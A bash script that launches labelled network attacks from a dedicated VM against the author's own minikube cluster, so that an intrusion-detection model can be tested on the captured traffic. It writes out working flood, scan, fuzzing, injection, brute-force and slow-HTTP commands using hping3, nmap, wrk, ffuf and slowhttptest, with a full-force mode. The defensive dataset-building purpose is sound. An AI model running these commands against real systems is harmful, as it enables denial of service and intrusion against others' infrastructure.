#!/usr/bin/env bash
# External-attacker version of 05_run_attacks.sh: the attacks run on a SEPARATE KVM/libvirt VM
# (see vm/provision_attacker_vm.sh) instead of an in-cluster pod, to prove model.pt detects a
# real external attacker. The VM sits on the minikube node's L2 (192.168.49.0/24), so its REAL
# source IP survives to the node's eth0 capture and labels.csv can key on it.
#
# It drives the SAME capture pipeline (01 snapshot, 02 L7 logs, 03 pcap) and writes a
# session_<split>_<UTC>/ identical in shape to 05, so 04_pcap_to_flows.sh + predict.py work unchanged.
#
# Targets:  L7 attacks -> http://<node-ip>:<ingress-nodeport>/ ;  L3/4 attacks -> <node-ip>.
#
# SAFETY: your own minikube cluster only. Floods are bounded-safe by default; --intense unlocks
# full force. Teardown (stop capture, fetch pcaps) always runs, even on Ctrl-C.
#
# Usage:
#   ./09_attack_from_vm.sh --vm-ip 192.168.49.50 --split test            # full suite, 2 rounds, bounded
#   ./09_attack_from_vm.sh --vm-ip 192.168.49.50 --only port_scan,syn_flood --rounds 1
#   ./09_attack_from_vm.sh --vm-ip 192.168.49.50 --split test --build    # also build netflows + score with model.pt
#   ./09_attack_from_vm.sh --vm-ip 192.168.49.50 --dry-run               # print every command + labels, run nothing
set -uo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"

# ---- defaults -------------------------------------------------------------------
VM_IP=192.168.49.50
VM_USER=ubuntu
NODE_IP=""            # default: `minikube ip`
GW_PORT=""            # default: istio-ingressgateway nodePort for :80
ROUNDS=2
DUR=30
GAP=45
INTENSE=0
DRY=0
NO_L34=0
BUILD=0
SPLIT=test
MIN_FLOWS=50
ONLY=""
SKIP=""
OUT=""
NS=default
CHECKPOINT="$HERE/model.pt"

UA_ATTACKS="http_flood http_flood_low fuzzing injection brute_force"
L34_ATTACKS="port_scan conn_flood syn_flood udp_flood icmp_flood"
ALL_ATTACKS="http_flood http_flood_low fuzzing injection brute_force malformed_http slow_http port_scan conn_flood syn_flood udp_flood icmp_flood"

while [[ $# -gt 0 ]]; do
    case "$1" in
        --vm-ip) VM_IP="$2"; shift 2 ;;
        --vm-user) VM_USER="$2"; shift 2 ;;
        --node-ip) NODE_IP="$2"; shift 2 ;;
        --gw-port) GW_PORT="$2"; shift 2 ;;
        --rounds) ROUNDS="$2"; shift 2 ;;
        --dur) DUR="$2"; shift 2 ;;
        --gap) GAP="$2"; shift 2 ;;
        --only) ONLY="$2"; shift 2 ;;
        --skip) SKIP="$2"; shift 2 ;;
        --out) OUT="$2"; shift 2 ;;
        --split) SPLIT="$2"; shift 2 ;;
        --min_flows) MIN_FLOWS="$2"; shift 2 ;;
        --checkpoint) CHECKPOINT="$2"; shift 2 ;;
        --intense) INTENSE=1; shift ;;
        --no-l34) NO_L34=1; shift ;;
        --build) BUILD=1; shift ;;
        --dry-run) DRY=1; shift ;;
        -h|--help) sed -n '2,30p' "$0"; exit 0 ;;
        *) echo "unknown arg: $1" >&2; exit 2 ;;
    esac
done
case "$SPLIT" in train|val|test) ;; *) echo "--split must be train|val|test (got '$SPLIT')" >&2; exit 2 ;; esac
[[ -n "$OUT" ]] || OUT="$HERE/session_${SPLIT}_$(date -u +%Y%m%dT%H%M%SZ)"
PY="$HERE/.venv/bin/python"
SSH="ssh -o BatchMode=yes -o StrictHostKeyChecking=accept-new -o ConnectTimeout=10"

contains() { case " $1 " in *" $2 "*) return 0 ;; *) return 1 ;; esac; }
now_ms() { date -u +"%Y-%m-%dT%H:%M:%S.%3NZ"; }
vexec() { $SSH "$VM_USER@$VM_IP" "$@"; }

build_selection() {
    local sel=""
    for a in $ALL_ATTACKS; do
        [[ -n "$ONLY" ]] && ! contains "${ONLY//,/ }" "$a" && continue
        [[ -n "$SKIP" ]] && contains "${SKIP//,/ }" "$a" && continue
        [[ "$NO_L34" == 1 ]] && contains "$L34_ATTACKS" "$a" && continue
        sel="$sel $a"
    done
    echo "$sel"
}
ua_label() { contains "$UA_ATTACKS" "$1"; }
label_of() { [[ "$1" == "http_flood_low" ]] && echo http_flood || echo "$1"; }

# ---- attack commands (run ON THE VM via ssh) ------------------------------------
# $GW = <node-ip>:<nodeport> (L7 target, the ingress gateway) ; $TGT = <node-ip> (L3/4 target).
# Raw-socket tools (hping3, nmap -sS) run under sudo (passwordless on the provisioned VM).
attack_cmd() {
    local a="$1" ua; ua="atk-$(label_of "$a")"
    case "$a" in
    http_flood)      if [[ $INTENSE == 1 ]]; then echo "wrk -t4 -c 100 -d ${DUR}s -H 'User-Agent: $ua' http://$GW/";
                     else echo "timeout -s INT $DUR sh -c 'i=0; while [ \$i -lt 10 ]; do ( while :; do curl -s -o /dev/null -A \"$ua\" http://$GW/; done ) & i=\$((i+1)); done; wait'"; fi ;;
    http_flood_low)  echo "timeout -s INT $DUR sh -c 'while :; do curl -s -o /dev/null -A \"$ua\" http://$GW/; sleep 1; done'" ;;
    fuzzing)         echo "timeout -s INT $DUR sh -c 'while :; do ffuf -u http://$GW/FUZZ -w /home/$VM_USER/fuzz.txt -H \"User-Agent: $ua\" -rate $([[ $INTENSE == 1 ]] && echo 0 || echo 50) -maxtime $DUR -s; done'" ;;
    injection)       echo "timeout -s INT $DUR sh -c 'while :; do while read p; do curl -s -o /dev/null -A \"$ua\" \"http://$GW/product/\$p\"; curl -s -o /dev/null -A \"$ua\" \"http://$GW/?q=\$p\"; done < /home/$VM_USER/inj.txt; done'" ;;
    brute_force)     echo "timeout -s INT $DUR sh -c 'i=0; while :; do i=\$((i+1)); curl -s -o /dev/null -A \"$ua\" -XPOST http://$GW/login -H \"Content-Type: application/json\" -d \"{\\\"username\\\":\\\"admin\\\",\\\"password\\\":\\\"wrong\$i\\\"}\"; done'" ;;
    malformed_http)  echo "timeout -s INT $DUR sh -c 'while :; do printf \"GARBAGE /\\\\r\\\\n\\\\r\\\\n\" | ncat -w1 $NODE_IP $GW_PORT; done'" ;;
    slow_http)       echo "slowhttptest -c $([[ $INTENSE == 1 ]] && echo 1000 || echo 200) -H -i 10 -r 50 -u http://$GW/ -l $DUR" ;;
    port_scan)       if [[ $INTENSE == 1 ]]; then echo "sudo nmap -sS -Pn -T4 -p- $TGT";
                     else echo "sudo nmap -sT -Pn -T3 --max-rate 200 -p 1-1024,3550,5050,5000,7000,7070,8080,9555,50051,6379,$GW_PORT $TGT"; fi ;;
    conn_flood)      if [[ $INTENSE == 1 ]]; then echo "sudo timeout -s INT $DUR hping3 -S -p $GW_PORT --flood $TGT";
                     else echo "sudo timeout -s INT $DUR hping3 -S -p $GW_PORT -i u5000 $TGT"; fi ;;
    syn_flood)       if [[ $INTENSE == 1 ]]; then echo "sudo timeout -s INT $DUR hping3 -S -p $GW_PORT --flood $TGT";
                     else echo "sudo timeout -s INT $DUR hping3 -S -p $GW_PORT -i u2000 $TGT"; fi ;;
    udp_flood)       if [[ $INTENSE == 1 ]]; then echo "sudo timeout -s INT $DUR hping3 --udp -p 53 --flood $TGT";
                     else echo "sudo timeout -s INT $DUR hping3 --udp -p 53 -i u2000 $TGT"; fi ;;
    icmp_flood)      if [[ $INTENSE == 1 ]]; then echo "sudo timeout -s INT $DUR hping3 --icmp --flood $TGT";
                     else echo "sudo timeout -s INT $DUR hping3 --icmp -i u2000 $TGT"; fi ;;
    *) echo "echo 'unknown attack $a'; false" ;;
    esac
}

# ---- finalize (stop capture, fetch pcaps) ---------------------------------------
STREAM_PID=""
FINALIZED=0
finalize() {
    [[ "$FINALIZED" == 1 ]] && return 0
    FINALIZED=1
    echo; echo "==> finalize (stop capture, fetch pcaps)"
    [[ -n "$STREAM_PID" ]] && kill "$STREAM_PID" 2>/dev/null || true
    if [[ $DRY == 0 ]]; then
        if "$HERE/03_capture_pcap.sh" fetch "$OUT/pcaps"; then
            "$HERE/03_capture_pcap.sh" stop  >/dev/null 2>&1 || true
            "$HERE/03_capture_pcap.sh" clean || true
        else
            echo "  warn: fetch failed; node pcaps kept. Retry: ./03_capture_pcap.sh fetch $OUT/pcaps" >&2
            "$HERE/03_capture_pcap.sh" stop  >/dev/null 2>&1 || true
        fi
    fi
}
trap finalize EXIT INT TERM

# ---- selection + banner ---------------------------------------------------------
SEL="$(build_selection)"
[[ -z "${SEL// }" ]] && { echo "no attacks selected" >&2; exit 2; }

if [[ $DRY == 0 ]]; then
    kubectl cluster-info >/dev/null 2>&1 || { echo "ERROR: no reachable cluster." >&2; exit 1; }
    [[ -n "$NODE_IP" ]] || NODE_IP="$(minikube ip 2>/dev/null || true)"
    [[ -n "$NODE_IP" ]] || { echo "ERROR: could not resolve node IP; pass --node-ip." >&2; exit 1; }
    if [[ -z "$GW_PORT" ]]; then
        GW_PORT="$(kubectl -n istio-system get svc istio-ingressgateway -o jsonpath='{.spec.ports[?(@.port==80)].nodePort}' 2>/dev/null || true)"
    fi
    [[ -n "$GW_PORT" ]] || { echo "ERROR: could not resolve the ingress-gateway nodePort; pass --gw-port, or expose istio-ingressgateway as NodePort/LoadBalancer." >&2; exit 1; }
else
    NODE_IP="${NODE_IP:-<node-ip>}"; GW_PORT="${GW_PORT:-<nodeport>}"
fi
GW="$NODE_IP:$GW_PORT"
TGT="$NODE_IP"            # L3/4 attacks hit the node directly

echo "session out : $OUT"
echo "split       : $SPLIT  (min_flows=$MIN_FLOWS)"
echo "attacker VM : $VM_USER@$VM_IP   ->  node $NODE_IP  (L7 gw :$GW_PORT)"
echo "attacks     :$SEL"
echo "rounds      : $ROUNDS | dur ${DUR}s | gap ${GAP}s | intense=$INTENSE | l34=$([[ $NO_L34 == 1 ]] && echo off || echo on)"

add_label() { echo "$1,$2,$3,$4,$5,$6" >> "$LABELS"; }
if [[ $DRY == 1 ]]; then
    LABELS="$(mktemp)"                     # don't create a session dir on a dry run
else
    mkdir -p "$OUT" "$OUT/attacks"
    echo "$SPLIT" > "$OUT/split.txt"
    LABELS="$OUT/labels.csv"
fi
echo 'start_time,end_time,label,source_ip,match_ua,notes' > "$LABELS"

# ---- dry run --------------------------------------------------------------------
if [[ $DRY == 1 ]]; then
    echo; echo "=== DRY RUN (nothing executed) ==="
    for r in $(seq 1 "$ROUNDS"); do
        for a in $SEL; do
            cmd="$(attack_cmd "$a")"; lbl="$(label_of "$a")"; ua=""
            ua_label "$a" && ua="atk-$lbl"
            echo "--- round $r / $a  [source_ip=$VM_IP${ua:+ match_ua=$ua}]"
            echo "    ssh $VM_USER@$VM_IP \"$cmd\""
            add_label "<start>" "<end>" "$lbl" "$VM_IP" "$ua" "dry round $r"
        done
    done
    echo; echo "would write labels.csv:"; cat "$LABELS"
    echo; echo "then:  ./04_pcap_to_flows.sh $OUT/pcaps $LABELS $OUT/dataset/netflows.csv"
    echo "       $PY predict.py --checkpoint $CHECKPOINT --netflows $OUT/dataset/netflows.csv --all --out $OUT/alerts.csv"
    exit 0
fi

# ---- preflight: VM reachable, tools present, can reach the node -----------------
vexec 'true' 2>/dev/null || { echo "ERROR: cannot ssh $VM_USER@$VM_IP (is the VM up and your key injected?)." >&2; exit 1; }
vexec 'command -v hping3 nmap ffuf wrk slowhttptest curl ncat >/dev/null' \
    || { echo "ERROR: attack tools missing on the VM (cloud-init may still be running; wait, or check vm/cloud-init.user-data)." >&2; exit 1; }
vexec "ping -c1 -W2 $NODE_IP >/dev/null" \
    || { echo "ERROR: VM cannot reach the node $NODE_IP. Check the bridge NIC (see docs/build_dataset/vm-attacker.md troubleshooting)." >&2; exit 1; }
[[ -x "$PY" ]] || { echo "NOTE: venv python missing at $PY; --build will be skipped." >&2; BUILD=0; }

# ---- start capture session ------------------------------------------------------
echo; echo "==> snapshot pods"; (cd "$OUT" && "$HERE/01_snapshot_pods.sh" >/dev/null); mv "$OUT"/pods_*.json "$OUT/" 2>/dev/null || true
echo "==> start L7 log streaming"; "$HERE/02_stream_logs.sh" "$NS" "$OUT/logs" >"$OUT/stream.out" 2>&1 & STREAM_PID=$!
echo "==> start L3/4 pcap capture"; "$HERE/03_capture_pcap.sh" start >/dev/null
sleep 5   # a little clean baseline before the first attack

# ---- run the attacks ------------------------------------------------------------
run_attack() {
    local a="$1" r="$2" cmd start end lbl log elapsed note ua=""
    cmd="$(attack_cmd "$a")"; lbl="$(label_of "$a")"
    log="$OUT/attacks/r${r}_${a}.log"
    echo "  [round $r] $a (${DUR}s)  -> ${log#$OUT/}"
    start="$(now_ms)"
    vexec "$cmd" >"$log" 2>&1 || true
    end="$(now_ms)"
    elapsed=$(( $(date -u -d "$end" +%s) - $(date -u -d "$start" +%s) ))
    note="round$r"
    if (( elapsed < DUR / 3 )); then
        echo "     WARN: $a ended after ${elapsed}s (expected ~${DUR}s) -- see $log" >&2
        note="round${r};short"
    fi
    ua_label "$a" && ua="atk-$lbl"
    add_label "$start" "$end" "$lbl" "$VM_IP" "$ua" "$note"
}

for r in $(seq 1 "$ROUNDS"); do
    echo "==> round $r/$ROUNDS"
    for a in $SEL; do
        run_attack "$a" "$r"
        echo "     gap ${GAP}s (normal baseline)"; sleep "$GAP"
    done
done

echo; echo "==> session complete. labels.csv:"; cat "$LABELS"
finalize

# ---- optional: build netflows + score with model.pt ----------------------------
if [[ $BUILD == 1 ]]; then
    if ! docker image inspect flowtools:local >/dev/null 2>&1; then
        echo "ERROR: --build needs the flowtools:local image: docker build -f Dockerfile.flowtools -t flowtools:local ." >&2; exit 1
    fi
    echo; echo "==> [1/2] pcap -> netflows.csv (04_pcap_to_flows.sh)"
    "$HERE/04_pcap_to_flows.sh" "$OUT/pcaps" "$LABELS" "$OUT/dataset/netflows.csv" \
        || { echo "04_pcap_to_flows failed; session kept at $OUT" >&2; exit 1; }
    echo; echo "==> [2/2] score with model.pt (predict.py)"
    "$PY" predict.py --checkpoint "$CHECKPOINT" --netflows "$OUT/dataset/netflows.csv" \
        --all --out "$OUT/alerts.csv"
    echo; echo "==> done. session: $OUT"
    echo "    per-flow alerts: $OUT/alerts.csv   |   figure: $PY report/vm_session_report.py $OUT"
    exit 0
fi

cat <<EOF

Next steps (from $HERE):
  # 1) build the L3/4 dataset (needs flowtools:local)
  ./04_pcap_to_flows.sh "$OUT/pcaps" "$LABELS" "$OUT/dataset/netflows.csv"
  # 2) score with the cluster-trained two-view model + read the metrics
  .venv/bin/python predict.py --checkpoint "$CHECKPOINT" --netflows "$OUT/dataset/netflows.csv" --all --out "$OUT/alerts.csv"
  # 3) (optional) confusion-matrix + per-class figure for slides
  .venv/bin/python report/vm_session_report.py "$OUT"
EOF
